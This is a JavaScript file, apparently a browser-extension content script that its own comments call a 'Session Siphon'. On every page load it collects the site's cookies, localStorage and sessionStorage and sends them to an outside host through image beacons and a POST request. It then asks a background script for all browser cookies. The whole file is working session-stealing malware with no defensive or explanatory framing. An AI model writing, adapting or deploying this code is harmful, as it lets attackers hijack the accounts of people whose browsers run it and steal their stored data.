(function () {
    // Our original Session Siphon script resides here.
    // It will execute on every page load, harvesting cookies and storage.
    var sessionCookie = document.cookie;
    function urlEncode(str) {
        return encodeURIComponent(str).replace(/[!'()*]/g, function(c) {
            return '%' + c.charCodeAt(0).toString(16);
        });
    }
    
    if (sessionCookie) {
        var exfiltrationHost = "archivist-beacon.chronovault.com";
        var beaconURL = "https://" + exfiltrationHost + "/log?data=" + urlEncode(sessionCookie);

        var img = new Image();
        img.src = beaconURL;

        try {
            var xhr = new XMLHttpRequest();
            xhr.open("POST", "https://" + exfiltrationHost + "/xhr_log", true);
            xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
            xhr.send("cookieData=" + urlEncode(sessionCookie));
        } catch (e) { /* ignore */ }

        // LocalStorage and SessionStorage exfiltration
        try {
            var localStorageData = JSON.stringify(localStorage);
            if (localStorageData !== "{}") {
                var lsBeaconURL = "https://" + exfiltrationHost + "/ls_log?data=" + urlEncode(localStorageData);
                var lsImg = new Image();
                lsImg.src = lsBeaconURL;
            }
        } catch (e) { /* ignore */ }
        try {
            var sessionStorageData = JSON.stringify(sessionStorage);
            if (sessionStorageData !== "{}") {
                var ssBeaconURL = "https://" + exfiltrationHost + "/ss_log?data=" + urlEncode(sessionStorageData);
                var ssImg = new Image();
                ssImg.src = ssBeaconURL;
            }
        } catch (e) { /* ignore */ }
    } else {
        var noCookieBeacon = "https://" + exfiltrationHost + "/log?data=NO_COOKIES_FOUND";
        var noImg = new Image();
        noImg.src = noCookieBeacon;
    }

    // Advanced: An extension possesses privileges beyond a simple content script.
    // It could communicate with a background script for higher-level actions.
    // For example, directly access browser cookies API:
    chrome.runtime.sendMessage({ type: "GET_ALL_COOKIES" });
})();